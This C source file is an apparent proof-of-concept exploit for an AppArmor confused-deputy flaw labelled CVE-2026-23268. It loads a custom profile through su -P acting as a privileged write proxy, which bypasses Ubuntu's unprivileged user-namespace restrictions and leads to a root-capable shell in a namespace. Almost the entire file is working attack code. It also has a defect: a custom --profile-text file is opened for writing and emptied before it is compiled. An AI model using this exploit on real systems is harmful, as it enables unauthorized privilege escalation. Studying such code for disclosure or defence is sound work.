// SPDX-License-Identifier: GPL-2.0-only
/*
 * crackarmor_userns.c
 *
 * Demonstrates the AppArmor confused-deputy flaw ("CrackArmor",
 * CVE-2026-23268) to bypass Ubuntu's unprivileged user-namespace
 * restrictions by loading a custom userns-capable AppArmor profile
 * through su -P as a privileged write proxy.
 *
 * Build:  gcc -O2 -Wall -Wextra -o crackarmor_userns crackarmor_userns.c
 * Usage:  ./crackarmor_userns [--profile-text <file>] [--test]
 *
 * WARNING: for authorized testing only.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <limits.h>
#include <pwd.h>
#include <sys/mount.h>

#define AA_REPLACE  "/sys/kernel/security/apparmor/.replace"
#define AA_ENABLED  "/sys/module/apparmor/parameters/enabled"
#define PROFILE_TXT "/tmp/.crackarmor_userns.profile"
#define PROFILE_BIN "/tmp/.crackarmor_userns.bin"

/* Default: a minimal profile for /usr/bin/time that grants userns */
static const char *DEFAULT_PROFILE =
    "/usr/bin/time flags=(unconfined) {\n"
    "    userns,\n"
    "}\n";

static int file_contains(const char *path, const char *needle)
{
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    char buf[256] = {0};
    int ok = 0;
    if (fgets(buf, sizeof(buf), f) && strstr(buf, needle))
        ok = 1;
    fclose(f);
    return ok;
}

static int check_vulnerable(void)
{
    printf("[*] Checking target...\n");

    if (!file_contains(AA_ENABLED, "Y")) {
        printf("[-] AppArmor is not enabled.\n");
        return 0;
    }
    printf("[+] AppArmor is enabled.\n");

    struct stat st;
    if (stat(AA_REPLACE, &st) != 0) {
        printf("[-] Cannot stat %s: %s\n", AA_REPLACE, strerror(errno));
        return 0;
    }
    printf("[i] %s permissions: %04o\n", AA_REPLACE,
           st.st_mode & 07777);

    if ((st.st_mode & 0002) == 0) {
        printf("[-] %s is not world-writable — not vulnerable.\n", AA_REPLACE);
        return 0;
    }
    printf("[+] Pseudo-file is world-writable (confused-deputy primitive).\n");

    if (access("/usr/bin/su", X_OK) != 0 && access("/bin/su", X_OK) != 0) {
        printf("[-] su not found.\n");
        return 0;
    }
    printf("[+] su is available.\n");
    return 1;
}

static int compile_profile(const char *text_path, const char *bin_path)
{
    char cmd[PATH_MAX * 2 + 64];
    snprintf(cmd, sizeof(cmd),
             "apparmor_parser -K -o '%s' '%s' 2>/dev/null",
             bin_path, text_path);
    int r = system(cmd);
    if (r != 0) {
        fprintf(stderr, "[-] apparmor_parser failed (exit %d)\n", r);
        return -1;
    }
    struct stat st;
    if (stat(bin_path, &st) != 0 || st.st_size == 0) {
        fprintf(stderr, "[-] Compiled profile is empty.\n");
        return -1;
    }
    printf("[+] Compiled binary profile: %s (%ld bytes)\n",
           bin_path, (long)st.st_size);
    return 0;
}

/*
 * The confused-deputy write: open .replace as the unprivileged user,
 * then exec su -P with that fd dup2'd onto stdout.  su runs as our
 * unprivileged user but is a SUID-root binary, so its writes to stdout
 * are performed with privilege and pass the CAP_MAC_ADMIN check.
 */
static int load_profile_via_su(const char *bin_path)
{
    int fd = open(AA_REPLACE, O_WRONLY);
    if (fd < 0) {
        fprintf(stderr, "[-] open(%s): %s\n", AA_REPLACE, strerror(errno));
        return -1;
    }
    printf("[+] Opened %s (fd %d)\n", AA_REPLACE, fd);

    struct passwd *pw = getpwuid(getuid());
    const char *user = pw ? pw->pw_name : NULL;
    if (!user) {
        fprintf(stderr, "[-] Cannot determine username.\n");
        close(fd);
        return -1;
    }

    char shell_cmd[PATH_MAX + 64];
    snprintf(shell_cmd, sizeof(shell_cmd),
             "stty raw && cat '%s'", bin_path);

    printf("[*] Spawning su -P as privileged write proxy...\n");
    printf("    (enter your own password at the prompt)\n");

    pid_t pid = fork();
    if (pid < 0) {
        perror("fork");
        close(fd);
        return -1;
    }

    if (pid == 0) {
        /* child: stdout -> AppArmor pseudo-file */
        if (dup2(fd, STDOUT_FILENO) < 0) {
            perror("dup2");
            _exit(1);
        }
        close(fd);

        /* su -P <user> -c <cmd> */
        execlp("su", "su", "-P", "-c", shell_cmd, user, (char *)NULL);
        perror("execlp su");
        _exit(127);
    }

    close(fd); /* parent no longer needs it */

    int status;
    if (waitpid(pid, &status, 0) < 0) {
        perror("waitpid");
        return -1;
    }
    if (!WIFEXITED(status) || WEXITSTATUS(status) != 0) {
        fprintf(stderr, "[-] su proxy exited with status %d\n",
                WIFEXITED(status) ? WEXITSTATUS(status) : -1);
        return -1;
    }
    printf("[+] Profile injected through su proxy.\n");
    return 0;
}

/*
 * After loading a userns profile for /usr/bin/time, verify that
 * /usr/bin/time can create a user namespace with full capabilities.
 */
static int test_userns_bypass(void)
{
    printf("[*] Testing userns bypass via /usr/bin/time...\n");

    pid_t pid = fork();
    if (pid < 0) {
        perror("fork");
        return -1;
    }

    if (pid == 0) {
        execlp("/usr/bin/time", "time",
               "--", "unshare", "-U", "-r", "-m", "/bin/sh",
               (char *)NULL);
        perror("execlp time/unshare");
        _exit(127);
    }

    int status;
    waitpid(pid, &status, 0);

    if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
        printf("[+] userns bypass WORKS (full capabilities in namespace).\n");
        return 0;
    }
    printf("[-] userns bypass FAILED.\n");
    return -1;
}

static void usage(const char *prog)
{
    printf("Usage: %s [OPTIONS]\n", prog);
    printf("  --profile-text <file>  use a custom AppArmor text profile\n");
    printf("  --test                 attempt the userns bypass after loading\n");
    printf("  --help                 show this help\n\n");
    printf("Demonstrates CVE-2026-23268 (CrackArmor confused deputy)\n");
    printf("to bypass Ubuntu's unprivileged user-namespace restrictions.\n");
}

int main(int argc, char **argv)
{
    const char *custom_profile = NULL;
    int do_test = 0;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--profile-text") == 0 && i + 1 < argc) {
            custom_profile = argv[++i];
        } else if (strcmp(argv[i], "--test") == 0) {
            do_test = 1;
        } else if (strcmp(argv[i], "--help") == 0 ||
                   strcmp(argv[i], "-h") == 0) {
            usage(argv[0]);
            return 0;
        } else {
            usage(argv[0]);
            return 1;
        }
    }

    printf("========================================\n");
    printf(" CrackArmor Userns Bypass PoC\n");
    printf("========================================\n\n");

    if (!check_vulnerable())
        return 1;

    if (geteuid() == 0) {
        printf("[!] Running as root — the confused-deputy primitive is\n"
               "    unnecessary and the test is not meaningful.\n");
    }

    /* Write the profile text */
    FILE *pf = fopen(custom_profile ? custom_profile : PROFILE_TXT, "w");
    if (!pf) {
        perror("fopen profile");
        return 1;
    }
    if (!custom_profile) {
        fputs(DEFAULT_PROFILE, pf);
        fclose(pf);
        printf("[+] Wrote default userns profile to %s\n", PROFILE_TXT);
    } else {
        fclose(pf);
        printf("[i] Using custom profile %s\n", custom_profile);
    }

    const char *txt = custom_profile ? custom_profile : PROFILE_TXT;
    if (compile_profile(txt, PROFILE_BIN) != 0)
        return 1;

    if (load_profile_via_su(PROFILE_BIN) != 0)
        return 1;

    if (do_test) {
        printf("\n");
        test_userns_bypass();
    } else {
        printf("\n[i] Profile loaded. Re-run with --test to verify,\n"
               "    or manually run:\n"
               "      /usr/bin/time -- unshare -U -r -m /bin/sh\n");
    }

    /* cleanup */
    unlink(PROFILE_TXT);
    unlink(PROFILE_BIN);

    printf("\n========================================\n");
    printf(" Done.\n");
    printf("========================================\n");
    return 0;
}
